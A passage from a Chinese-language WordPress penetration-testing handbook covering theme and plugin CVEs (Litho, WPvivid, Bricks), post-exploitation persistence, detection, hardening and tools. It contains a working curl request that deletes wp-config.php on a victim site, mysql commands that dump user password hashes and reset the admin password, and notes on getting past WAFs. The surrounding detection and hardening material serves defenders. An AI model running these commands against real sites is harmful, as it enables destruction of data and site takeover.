- RCE 条件：日志投毒与可包含的 PHP 文件；该路径只有一句限定。

检测清单：

- 任何把请求路径拼进 `include()`/`require()`/读取 sink、又没有 `realpath()` 包含校验的 handler。
- 寻找到达预期模板目录之外的穿越模式（`../`）。

加固：

- 强制模板 allowlist；用 `realpath()` 解析，并要求 `str_starts_with(realpath(file), realpath(allowed_base))`。
- 归一化输入；拒绝穿越序列与绝对路径；`sanitize_file_name()` 只用于文件名，不用于完整路径。

## 8.5 Litho 任意文件删除（< 3.1）

### 8.5.1 机制

WordPress 主题/插件常通过 `wp_ajax_` 与 `wp_ajax_nopriv_` 钩子暴露 AJAX handler。当使用 **_nopriv_** 变体时，**回调对未登录访问者可达**，因此任何敏感动作还必须实现：

1. **capability 检查**（例如 `current_user_can()` 或至少 `is_user_logged_in()`）。
2. **CSRF nonce**，用 `check_ajax_referer()`/`wp_verify_nonce()` 校验。
3. **严格的输入清洗/校验**。

Litho 多用途主题（< 3.1）在 *Remove Font Family* 功能中漏掉了这三项控制，发布了以下代码（简化）<sup>[1]</sup>：

```php
function litho_remove_font_family_action_data() {
    if ( empty( $_POST['fontfamily'] ) ) {
        return;
    }
    $fontfamily = str_replace( ' ', '-', $_POST['fontfamily'] );
    $upload_dir = wp_upload_dir();
    $srcdir  = untrailingslashit( wp_normalize_path( $upload_dir['basedir'] ) ) . '/litho-fonts/' . $fontfamily;
    $filesystem = Litho_filesystem::init_filesystem();

    if ( file_exists( $srcdir ) ) {
        $filesystem->delete( $srcdir, FS_CHMOD_DIR );
    }
    die();
}
add_action( 'wp_ajax_litho_remove_font_family_action_data',        'litho_remove_font_family_action_data' );
add_action( 'wp_ajax_nopriv_litho_remove_font_family_action_data', 'litho_remove_font_family_action_data' );
```

引入的问题：

* **未认证访问**——注册了 `wp_ajax_nopriv_` 钩子。
* **无 nonce/capability 检查**——任何访问者都能命中端点。
* **无路径清洗**——用户可控的 `fontfamily` 字符串未经过滤即拼接到文件系统路径，允许经典 `../../` 穿越。

### 8.5.2 怎么用

穿越允许攻击者逃出预期的 `litho-fonts` 目录，删除 PHP/Web 服务器账号可写的文件。典型布局下，以下请求针对 `wp-config.php`：

```bash
curl -X POST https://victim.com/wp-admin/admin-ajax.php \
     -d 'action=litho_remove_font_family_action_data' \
     -d 'fontfamily=../../../wp-config.php'
```

从 `<wp-root>/wp-content/uploads/litho-fonts/` 出发，三段 `../` 到达 WordPress 根目录；所需深度随配置的上传路径变化。删除 `wp-config.php` 会造成故障，并可能暴露重配置/安装流程；要把它变成接管，还取决于文件系统权限与攻击者提供可达数据库配置的能力。

其他有影响的目标包括插件/主题 `.php` 文件（用于破坏安全插件）或 `.htaccess` 规则。

### 8.5.3 条件、检测与加固

检测清单：

- 任何调用文件系统辅助函数（`copy()`、`unlink()`、`$wp_filesystem->delete()` 等）的 `add_action( 'wp_ajax_nopriv_...')` 回调。
- 未清洗用户输入被拼接到路径（`$_POST`、`$_GET`、`$_REQUEST`）。
- 缺少 `check_ajax_referer()` 与 `current_user_can()`/`is_user_logged_in()`。

加固：注册 AJAX 动作前移除 nopriv 变体；对文件名做 allowlist 与 `realpath()` 包含校验；为删除类操作增加 capability 与 nonce 双重检查。

## 8.6 WPvivid 解密失败 → 可预测密钥 → 任意文件写（≤ 0.9.123）

### 8.6.1 机制

审查接受加密传输元数据的备份/迁移接收端。WPvivid Backup 至 0.9.123 中，`decrypt_message()` 把 RSA 解密失败返回的 `false` 传入 phpseclib 的 Rijndael 密钥初始化，得到可预测的 null-byte key。该路径要求可选的 **receive backup from another site** 功能处于活动状态并有 active key。`wpvivid_action=send_to_site` 接收端还信任解密后的文件名，因此路径穿越可写到备份目录之外，包括可执行的 PHP 路径。接收功能默认关闭，生成的 key 在 24 小时内过期<sup>[44]</sup>。

### 8.6.2 怎么用

白盒检查：跟踪 RSA 解密结果进入对称密码初始化，确认失败会停止处理；再确认目标使用 basename 与扩展名 allowlist。

黑盒确认（在启用接收端的实验环境）：发送故意无效的 wrapped key，以及一个加密的**良性、非 PHP** 文件并带穿越文件名，验证它是否出现在备份目录之外。版本字符串或暴露的接收端而没有 active transfer key，不足以证明可利用性<sup>[44]</sup>。

### 8.6.3 条件与失败场景

- 插件版本 ≤ 0.9.123，修复版本 0.9.124（CVE-2026-1357）；接收功能默认关闭，需要 active key，且 key 24 小时内过期<sup>[44]</sup>。
- 黑盒测试必须具备创建有效加密负载的条件；仅凭版本号不能判定可利用。

## 8.7 Bricks 公开 nonce → eval RCE（≤ 1.9.6）

### 8.7.1 机制

对于带服务端预览或渲染 API 的页面构建器，应追踪客户端可控的元素设置进入 query editor、代码块与 `eval()` 的路径。当主题把同一个 nonce 打印到公开 HTML 时，有效 nonce 并不是授权。Bricks Builder 至 1.9.6 中，公开的 `bricksData.nonce` 通过了 `POST /wp-json/bricks/v1/render_element` 的权限回调；提供的 `loopElement.settings.query.queryEditor` 随后经 `Bricks\Query` 到达 `eval()`，允许未认证 PHP 执行。单独的 AJAX 路由有用户权限检查，因此必须独立测试 REST 路由<sup>[42][43]</sup>。

### 8.7.2 怎么用

在隔离的授权实例上，抓取公开页面并定位 `bricksData.nonce`，然后在 `queryEditor` 中提交无害 PHP 表达式并设置 `useQueryEditor: true`。把其渲染结果与无效 nonce、修补后的主题对比。仅在 HTML 中找到 nonce 或发现注册路由，并不证明 PHP sink 可达。源码审计时，跟踪每个预览回调经过权限检查与渲染辅助函数到任何 PHP 求值器的路径；在用户可控代码到达求值器前要求 capability 检查<sup>[42][43]</sup>。

### 8.7.3 条件与失败场景

- 主题版本 ≤ 1.9.6；`useQueryEditor` 等前置条件需按实际代码确认<sup>[42]</sup>。
- 公开 nonce 与已注册路由只是线索，不证明 sink 可达。
- 修补版本 1.9.6.1（CVE-2024-25600）<sup>[42][43]</sup>。

# 0x09 后利用与持久化

## 9.1 数据库取密与改密

### 9.1.1 机制

取得数据库凭据（例如读取 `wp-config.php`）或数据库访问后，可以直接读写 `wp_users` 表；该表保存 `user_login` 与 `user_pass`。

### 9.1.2 怎么用

读取登录名与密码哈希：

```bash
mysql -u <USERNAME> --password=<PASSWORD> -h localhost -e "use wordpress;select concat_ws(':', user_login, user_pass) from wp_users;"
```

修改管理员密码：

```bash
mysql -u <USERNAME> --password=<PASSWORD> -h localhost -e "use wordpress;UPDATE wp_users SET user_pass=MD5('hacked') WHERE ID = 1;"
```

注意：该 `UPDATE` 未给出适用版本与哈希兼容性依据；`MD5()` 写入后能否登录需按目标版本核实，不能据此推断通用行为。

### 9.1.3 条件与失败场景

- 需要数据库凭据或对数据库主机的访问；`wp-config.php` 可能只给出受限数据库用户。
- 密码哈希格式随 WordPress 版本变化，直接写 `MD5()` 不保证可登录。
- 直接改库会绕过应用层审计与通知，应作为受控环境中的最后手段。

## 9.2 MU-plugin 持久化与隐藏 REST 上传后门

### 9.2.1 机制

`WPMU_PLUGIN_DIR` 默认是 `wp-content/mu-plugins`。WordPress 会在普通插件之前自动加载该目录顶层的 PHP 文件；它们不出现在默认 Plugins 列表，不被记录为普通已激活插件，没有常规更新提示，也无法从标准工作流禁用。因此，拥有任意写原语的攻击者可以在该目录放一个 PHP loader，获得低可见性的持久化。应检查单独的 **Must-Use** 视图与实际文件系统，而不是只依赖普通插件清单<sup>[30]</sup>。

一种实用模式是一次性常规插件或安装器创建 MU-plugin，然后停用并删除自身。一个被恢复的实现注册了不常见的 REST 路由 `wp-sec/v1/upload`，校验硬编码凭据，接受 WordPress 根目录下攻击者选择的路径，并显式允许 `.php`。凭据保护的是一个任意文件写后门，而不是修复它：任何恢复该凭据的人都能在 Web 根目录下 POST webshell 并获得 PHP 执行<sup>[31]</sup>。

### 9.2.2 怎么用

在授权评估或事件响应中，枚举自动加载目录与 REST namespace，并审查每个上传回调的 capability 检查、规范路径包含、扩展名 allowlist 与可执行 Web 目录之外的放置：

```bash
# The location can be changed in wp-config.php
grep -nE 'WPMU_PLUGIN_(DIR|URL)' wp-config.php
find wp-content/mu-plugins -maxdepth 2 -type f -printf '%TY-%Tm-%Td %TT %p\n' 2>/dev/null
wp plugin list --status=must-use --fields=name,status,version

# REST discovery and source review
curl -s https://target.example/wp-json/ | jq -r '.routes | keys[]' | grep -Ei 'upload|file|wp-sec'
grep -RniE 'register_rest_route|move_uploaded_file|file_put_contents|fopen|copy|ABSPATH|WPMU_PLUGIN_DIR' wp-content/mu-plugins
```

### 9.2.3 检测与响应

高信号 artifact：新建的 `mu-plugins` 目录；`permission_callback` 把请求数据与内嵌 secret 比较的 REST 注册；目标路径派生自客户端输入；自删除安装器；成功的 `POST /wp-json/<namespace>/<route>` 之后紧跟对新写入 PHP 文件的请求。还要调查保存 payload URL 或 `off` 开关的小型可写状态文件：独立的控制器可以轮换基础设施或切换注入内容，而无需替换主插件。异常的缓存插件停用或 `WP_CACHE` 移除，可能被用来确保动态诱饵被一致地提供<sup>[31]</sup>。

与该入侵常搭配的客户端投递阶段见 Clipboard Hijacking / ClickFix（待建）与 PowerShell 下载执行（待建）。

# 0x0A 防御与工具

## A.1 检测与 WAF

通用边缘/服务端 WAF 针对宽泛模式（SQLi、XSS、LFI）调优。许多高影响的 WordPress/插件缺陷是应用特定的逻辑/认证 bug，除非引擎理解 WordPress 路由与插件语义，否则看起来像良性流量<sup>[5][11]</sup>。

攻击侧要点：

- 用干净的 payload 打插件专属端点：`admin-ajax.php?action=...`、`wp-json/<namespace>/<route>`、自定义文件 handler、shortcode。
- 先走未授权路径（AJAX `nopriv`、`permission_callback` 宽松的 REST、公开 shortcode）；默认 payload 往往无需混淆即可成功。
- 典型高影响案例：提权（访问控制破坏）、任意文件上传/下载、LFI、开放重定向。

防御侧要点：

- 不要依赖通用 WAF 签名保护插件 CVE；实现应用层、漏洞专属的虚拟补丁，或快速更新。
- 在代码中优先使用正向安全校验（capability、nonce、严格输入校验），而不是负向正则过滤。

从各漏洞节可汇总出的高信号检测项：

- `wp-content/mu-plugins` 下新增文件，以及不出现在普通插件清单中的 Must-Use 条目<sup>[30]</sup>。
- REST 路由注册中的 `permission_callback => '__return_true'`，或仅凭内嵌 secret/客户端头设置用户上下文<sup>[12][6]</sup>。
- 未认证 `POST /wp-admin/admin-ajax.php` 后紧跟该用户会话的已认证请求<sup>[10]</sup>。
- 直接请求插件文件返回 `403` 但通过 WordPress 路由仍执行；插件文件与主题模板的异常修改<sup>[47]</sup>。
- 新 Application Password、`authorize-application.php` 的异常访问、REST 建页后紧接插件 ZIP 上传<sup>[19]</sup>。

## A.2 加固

**保持更新。** 让 WordPress 核心、插件与主题保持最新，并配合适合部署的 staging 与备份。核心更新可在 `wp-config.php` 中配置：

```bash
define( 'WP_AUTO_UPDATE_CORE', true );
```

插件与主题的更新过滤器应放在插件中——最好是 must-use plugin——而不是直接放在 `wp-config.php`，因为 WordPress 在该文件中尚未完全加载<sup>[28]</sup>：

```php
add_filter( 'auto_update_plugin', '__return_true' );
add_filter( 'auto_update_theme', '__return_true' );
```

只安装可信、仍在维护的 WordPress 插件与主题，移除不再需要的组件<sup>[29]</sup>。

**安全插件。** 可选组件包括：

- Wordfence Security（[插件页](https://wordpress.org/plugins/wordfence/)）
- Sucuri Security（[插件页](https://wordpress.org/plugins/sucuri-scanner/)）
- iThemes Security（[插件页](https://wordpress.org/plugins/better-wp-security/)）

**其他建议：**

- 在确保存在另一个管理员后，重命名或移除可预测的旧 **admin** 账号；仅改用户名不是主要防御。
- 使用**强且唯一的口令**与 **2FA**。
- 定期审查用户与 capability。
- 限制登录尝试并监控口令猜测。
- 在运营上合适时，按网络或额外认证层限制 `/wp-login.php` 与敏感的 `/wp-admin/` 路由。不要重命名并不存在的 `wp-admin.php` 核心文件，并考虑 `wp-admin/admin-ajax.php` 等必需的公开端点<sup>[29]</sup>。

针对具体漏洞的加固要点已在各节列出：nonce 不等于授权，安装器操作必须检查 `install_plugins`/`activate_plugins`，文件路径必须做规范包含与扩展名 allowlist，备份接收端必须停止处理解密失败。

## A.3 工具

| 工具 | 用途 | 位置/说明 |
|---|---|---|
| curl | 版本、用户、备份、REST 与 AJAX 端点探测 | 各枚举与 PoC 节 |
| WPScan | 版本、插件、主题、备份与用户枚举；`bf`/`cb`/`dbe` 检查<sup>[40][41]</sup> | 3.2、3.3 |
| cmsmap | WordPress 自动化扫描 | 3.3 |
| Nuclei | WordPress workflow 指纹与模板扫描<sup>[46]</sup> | 3.3 |
| wpxploit | XML-RPC 检查自动化（[项目页](https://github.com/relarizky/wpxploit)） | 4.1 |
| QuickPress | 检查 `pingback.ping` 与 oEmbed proxy 请求行为（参考资料 [26]） | 4.5 |
| WPXStrike | 把 XSS 升级为提权/RCE（[项目页](https://github.com/nowak0x01/WPXStrike)） | 6.2 |
| wp2shell | `check`/`--confirm-sqli`/`read --preset users`<sup>[39]</sup> | 6.1 |
| Metasploit | `wp_admin_shell_upload` 等模块 | 5.1、5.2.3 |
| Burp Suite | 观察 REST/AJAX 请求与响应 | 各类插件漏洞 |

## 参考资料

- [1] Unauthenticated Arbitrary File Deletion Vulnerability in Litho Theme — [原文](https://patchstack.com/articles/unauthenticated-arbitrary-file-delete-vulnerability-in-litho-the/)
- [2] Multiple Critical Vulnerabilities Patched in WP Job Portal Plugin — [原文](https://patchstack.com/articles/multiple-critical-vulnerabilities-patched-in-wp-job-portal-plugin/)
- [3] Rare Case of Privilege Escalation in ASE Plugin Affecting 100k+ Sites — [原文](https://patchstack.com/articles/rare-case-of-privilege-escalation-in-ase-plugin-affecting-100k-sites/)
- [4] ASE 7.6.3 changeset – delete original roles on profile update — [原文](https://plugins.trac.wordpress.org/changeset/3211945/admin-site-enhancements/tags/7.6.3/classes/class-view-admin-as-role.php?old=3208295&old_path=admin-site-enhancements%2Ftags%2F7.6.2%2Fclasses%2Fclass-view-admin-as-role.php)
- [5] Hosting security tested: 87.8% of vulnerability exploits bypassed hosting defenses — [原文](https://patchstack.com/articles/hosting-security-tested-87-percent-of-vulnerability-exploits-bypassed-hosting-defenses/)
- [6] WooCommerce Payments ≤ 5.6.1 – Unauth privilege escalation via trusted header (Patchstack DB) — [原文](https://patchstack.com/database/wordpress/plugin/woocommerce-payments/vulnerability/wordpress-woocommerce-payments-plugin-5-6-1-unauthenticated-privilege-escalation-vulnerability)
- [7] Hackers exploiting critical WordPress WooCommerce Payments bug — [原文](https://www.bleepingcomputer.com/news/security/hackers-exploiting-critical-wordpress-woocommerce-payments-bug/)
- [8] Unpatched Privilege Escalation in Service Finder Bookings Plugin — [原文](https://patchstack.com/articles/unpatched-privilege-escalation-in-service-finder-bookings-plugin/)
- [9] Service Finder Bookings privilege escalation – Patchstack DB entry — [原文](https://patchstack.com/database/wordpress/plugin/sf-booking/vulnerability/wordpress-service-finder-booking-6-0-privilege-escalation-vulnerability)
- [10] Unauthenticated Broken Authentication Vulnerability in WordPress Jobmonster Theme — [原文](https://patchstack.com/articles/unauthenticated-broken-authentication-vulnerability-in-wordpress-jobmonster-theme/)
- [11] Q3 2025's most exploited WordPress vulnerabilities and how RapidMitigate blocked them — [原文](https://patchstack.com/articles/q3-2025s-most-exploited-wordpress-vulnerabilities-and-how-patchstacks-rapidmitigate-blocked-them/)
- [12] OttoKit (SureTriggers) ≤ 1.0.82 – Privilege Escalation (Patchstack DB) — [原文](https://patchstack.com/database/wordpress/plugin/suretriggers/vulnerability/wordpress-suretriggers-1-0-82-privilege-escalation-vulnerability)
- [13] FunnelKit Automations ≤ 3.5.3 – Unauthenticated arbitrary plugin installation (Patchstack DB) — [原文](https://patchstack.com/database/wordpress/plugin/wp-marketing-automations/vulnerability/wordpress-recover-woocommerce-cart-abandonment-newsletter-email-marketing-marketing-automation-by-funnelkit-plugin-3-5-3-missing-authorization-to-unauthenticated-arbitrary-plugin-installation-vulnerability)
- [14] Depicter Slider ≤ 3.6.1 – Unauthenticated SQLi via s parameter (Patchstack DB) — [原文](https://patchstack.com/database/wordpress/plugin/depicter/vulnerability/wordpress-depicter-slider-plugin-3-6-1-unauthenticated-sql-injection-via-s-parameter-vulnerability)
- [15] Kubio AI Page Builder ≤ 2.5.1 – Unauthenticated LFI (Patchstack DB) — [原文](https://patchstack.com/database/wordpress/plugin/kubio/vulnerability/wordpress-kubio-ai-page-builder-plugin-2-5-1-unauthenticated-local-file-inclusion-vulnerability)
- [16] Critical Arbitrary File Upload Vulnerability in Motors Theme Affecting 20k+ Sites — [原文](https://patchstack.com/articles/critical-arbitrary-file-upload-vulnerability-in-motors-theme-affecting-20k-sites/)
- [17] nowak0x01.github.io - Papers — [原文](https://nowak0x01.github.io/papers/76bc0832a8f682a7e0ed921627f85d1d.html)
- [18] nowotarski.info - Wordpress Nonce Authorization — [原文](https://nowotarski.info/wordpress-nonce-authorization)
- [19] XSS2Shell: WordPress Preauth XSS to RCE Chain — [原文](https://pwn.ai/blog/xss2shell)
- [20] WordPress 7.0.3 security release — [原文](https://wordpress.org/news/2026/08/wordpress-7-0-3-release/)
- [21] Editing wp-config.php – WordPress Advanced Administration Handbook — [原文](https://developer.wordpress.org/advanced-administration/wordpress/wp-config/)
- [22] WordPress XML-RPC API and server implementation — [原文](https://developer.wordpress.org/reference/classes/wp_xmlrpc_server/)
- [23] New XML Sitemaps Functionality in WordPress 5.5 — [原文](https://make.wordpress.org/core/2020/07/22/new-xml-sitemaps-functionality-in-wordpress-5-5/)
- [24] WordPress User Roles and Capabilities — [原文](https://developer.wordpress.org/apis/security/user-roles-and-capabilities/)
- [25] wp_xmlrpc_server::pingback_ping() and safe remote URL validation — [原文](https://developer.wordpress.org/reference/classes/wp_xmlrpc_server/pingback_ping/)
- [26] QuickPress WordPress request checks — [原文](https://github.com/t0gu/quickpress/blob/master/core/req.go)
- [27] WordPress nonces are not authorization — [原文](https://developer.wordpress.org/apis/security/nonces/)
- [28] Configuring WordPress automatic background updates — [原文](https://developer.wordpress.org/advanced-administration/upgrade/upgrading/)
- [29] Hardening WordPress — [原文](https://developer.wordpress.org/advanced-administration/security/hardening/)
- [30] Must Use Plugins – WordPress Advanced Administration Handbook — [原文](https://developer.wordpress.org/advanced-administration/plugins/mu-plugins/)
- [31] Thousands of Hacked WordPress Sites, One Operation: Unmasking StopAndProtect — [原文](https://research.checkpoint.com/2026/thousands-of-hacked-wordpress-sites-one-operation-unmasking-stopandprotect/)
- [32] Click2Shell: Preauth WordPress Core Theme Preview Injection to RCE Chain — [原文](https://pwn.ai/blog/click2shell)
- [33] WordPress Core changeset 63664: escape the theme-install selector — [原文](https://core.trac.wordpress.org/changeset/63664)
- [34] WordPress 7.1.1 Maintenance and Security Release — [原文](https://wordpress.org/news/2026/09/wordpress-7-1-1-maintenance-and-security-release/)
- [35] Searchlight Cyber: wp2shell discovery and exploit chain — [原文](https://slcyber.io/research-center/exploit-brokers-pay-500000-for-a-wordpress-rce-i-found-one-with-gpt5-6/)
- [36] Eye Security: wp2shell incident response guide — [原文](https://research.eye.security/wp2shell-defenders-guide/)
- [37] WordPress batch-route confusion advisory — [原文](https://github.com/WordPress/wordpress-develop/security/advisories/GHSA-ff9f-jf42-662q)
- [38] WordPress WP_Query SQL injection advisory — [原文](https://github.com/WordPress/wordpress-develop/security/advisories/GHSA-fpp7-x2x2-2mjf)
- [39] wp2shell public proof of concept — [原文](https://github.com/Icex0/wp2shell-poc)
- [40] WPScan usage and backup folder enumeration — [原文](https://github.com/wpscanteam/wpscan/blob/master/README.md)
- [41] WPScan 4.0 release changes — [原文](https://wpscan.com/blog/wpscan-4-0-0-were-back/)
- [42] Snicco: Bricks server-side render and query editor research — [原文](https://snicco.io/vulnerability-disclosure/bricks/unauthenticated-rce-in-bricks-1-9-6)
- [43] Patchstack: Bricks render endpoint analysis — [原文](https://patchstack.com/articles/critical-rce-patched-in-bricks-builder-theme/)
- [44] Wordfence: WPvivid backup receiver decryption and filename analysis — [原文](https://www.wordfence.com/blog/2026/02/800000-wordpress-sites-affected-by-arbitrary-file-upload-vulnerability-in-wpvivid-backup-wordpress-plugin/)
- [45] Fast Backups public archive URL behavior — [原文](https://wordpress.org/plugins/fast-backups/)
- [46] ProjectDiscovery WordPress Nuclei workflow — [原文](https://github.com/projectdiscovery/nuclei-templates/blob/main/workflows/wordpress-workflow.yaml)
- [47] 0xdf — HTB: MakeSense — [原文](https://0xdf.gitlab.io/2026/10/31/htb-makesense.html)
- [48] [WordPress WP_oEmbed class](https://developer.wordpress.org/reference/classes/wp_oembed/)
- [49] [WP_oEmbed_Controller::get_proxy_item_permissions_check()](https://developer.wordpress.org/reference/classes/wp_oembed_controller/get_proxy_item_permissions_check/)
